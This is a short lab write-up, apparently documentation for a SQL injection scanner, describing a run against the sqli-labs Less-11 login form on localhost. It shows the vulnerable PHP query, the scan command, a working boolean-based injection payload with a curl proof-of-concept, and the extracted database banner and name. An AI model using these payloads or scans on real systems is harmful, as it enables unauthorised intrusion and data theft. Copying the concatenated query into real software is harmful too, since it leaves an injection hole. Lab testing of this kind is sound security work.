# LAB-16 — sqli-labs Less-11 (POST login form)

**Target** `POST http://127.0.0.1:8081/Less-11/`
**Transcript** [`../transcripts/LAB-16-sqlilabs-less11-post.txt`](../transcripts/LAB-16-sqlilabs-less11-post.txt)

Less-11 is the login form: `uname` and `passwd` are concatenated into

```php
$sql = "SELECT username, password FROM users WHERE username='$uname' AND password='$passwd' LIMIT 0,1";
```

## The run

`--test-parameter` restricts testing to `uname`, so the scan does not spend
requests on `passwd` and `submit`:

```sh
sqlex -u "http://127.0.0.1:8081/Less-11/" \
      -d "uname=admin&passwd=admin&submit=Submit" \
      -b --flush-session --threads 8 --test-parameter uname --banner --current-db
```

## Result

```
[SUCCESS] 'uname' is vulnerable
  Payload  : ' AND 06819=6819-- wXyW

[POC] curl -sS -k -i -X POST \
      --data-raw 'uname=admin%27%20AND%2006819%3D6819--%20wXyW&passwd=admin&submit=Submit' \
      'http://127.0.0.1:8081/Less-11/'

[INFO] banner: '5.5.44-0ubuntu0.14.04.1'
[INFO] current database: 'security'
```

261 requests, 0.5s.

## Notes

- The evidence is `Page Ratio` only. A failed login and a successful one differ
  in page *content* but the content length is close enough that the length
  comparison alone would not have been safe — which is why the detector requires
  the discriminators it recorded at detection time to be the same ones observed
  during extraction.
- The untouched parameters are preserved verbatim in the PoC body, so the request
  still satisfies the form handler.
